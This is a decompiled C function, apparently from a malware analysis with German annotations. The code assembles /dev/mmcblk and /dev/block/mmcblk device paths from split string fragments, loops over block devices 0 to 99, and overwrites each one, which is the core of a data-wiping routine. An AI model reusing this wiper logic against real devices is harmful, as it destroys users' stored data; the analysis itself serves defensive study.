/*
Der Code stellt aus einzelnen Stringstücken /dev/mmcblock und /dev/block/mmcblock her und iteriert von
mmcblock0 - mmcblock 99
Er öffnet jeden Block und überschreibt ihn 
*/
void FUN_UeberschreibenVonDevBlockMMCblk00_99(void)

{
  char *pcVar1;
  char cVar2;
  char cVar3;
  char cVar4;
  uint *puVar5;
  uint *puVar6;
  uint local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined2 local_54;
  undefined2 local_52;
  undefined2 local_50;
  undefined2 local_4e;
  undefined2 local_4c;
  undefined2 local_4a;
  undefined2 local_48;
  undefined2 local_46;
  undefined2 local_44;
  undefined2 local_42;
  char local_40 [4];
  char local_3c [4];
  char local_38 [4];
  char local_34 [4];
  char local_30 [4];
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  
  puVar6 = &local_60;
  FUN_Memcopy_Zieladresse_GeschreibenerWert_Groesse_(puVar6,0,0x40);
  local_54 = 0x5800;
  local_60 = 0x2f646576;
  local_5c = 0x2f6d6d63;
  local_58 = 0x626c6b58;
  local_40[0] = '/';
  local_40[1] = 'd';
  local_40[2] = 'e';
  local_40[3] = 'v';
  local_30[0] = 'k';
  local_30[1] = 'X';
  local_30[2] = 'X';
  local_30[3] = '\0';
  local_3c[0] = '/';
  local_3c[1] = 'b';
  local_3c[2] = 'l';
  local_3c[3] = 'o';
  local_38[0] = 'c';
  local_38[1] = 'k';
  local_38[2] = '/';
  local_38[3] = 'm';
  local_34[0] = 'm';
  local_34[1] = 'c';
  local_34[2] = 'b';
  local_34[3] = 'l';
  local_52 = 0;
  local_50 = 0;
  local_4e = 0;
  local_4c = 0;
  local_4a = 0;
  local_48 = 0;
  local_46 = 0;
  local_44 = 0;
  local_42 = 0;
  local_2c = 0;
  local_28 = 0;
  local_24 = 0;
  puVar5 = puVar6;
  do {
    pcVar1 = FUN_strlen((int *)puVar5);
    (pcVar1 + (int)puVar5)[-1] = '\0';
    cVar3 = '0';
    do {
      (pcVar1 + (int)puVar5)[-2] = cVar3;
      FUN_GeraetOeffnenGroesseUeberpruefenWriteSyncSchliessen();
      cVar3 = cVar3 + '\x01';
    } while (cVar3 != ':');
    puVar5 = puVar5 + 8;
  } while (puVar5 != (uint *)&stack0xffffffe0);
  do {
    pcVar1 = FUN_strlen((int *)puVar6);
    cVar3 = '1';
    do {
      (pcVar1 + (int)puVar6)[-1] = cVar3;
      cVar4 = '1';
      do {
        pcVar1[(int)puVar6] = cVar4;
        FUN_GeraetOeffnenGroesseUeberpruefenWriteSyncSchliessen();
        cVar4 = cVar4 + '\x01';
        cVar2 = cVar3 + '\x01';
      } while (cVar4 != ':');
      cVar3 = cVar2;
    } while (cVar2 != ':');
    puVar6 = puVar6 + 8;
  } while (puVar6 != (uint *)&stack0xffffffe0);
  return;
}

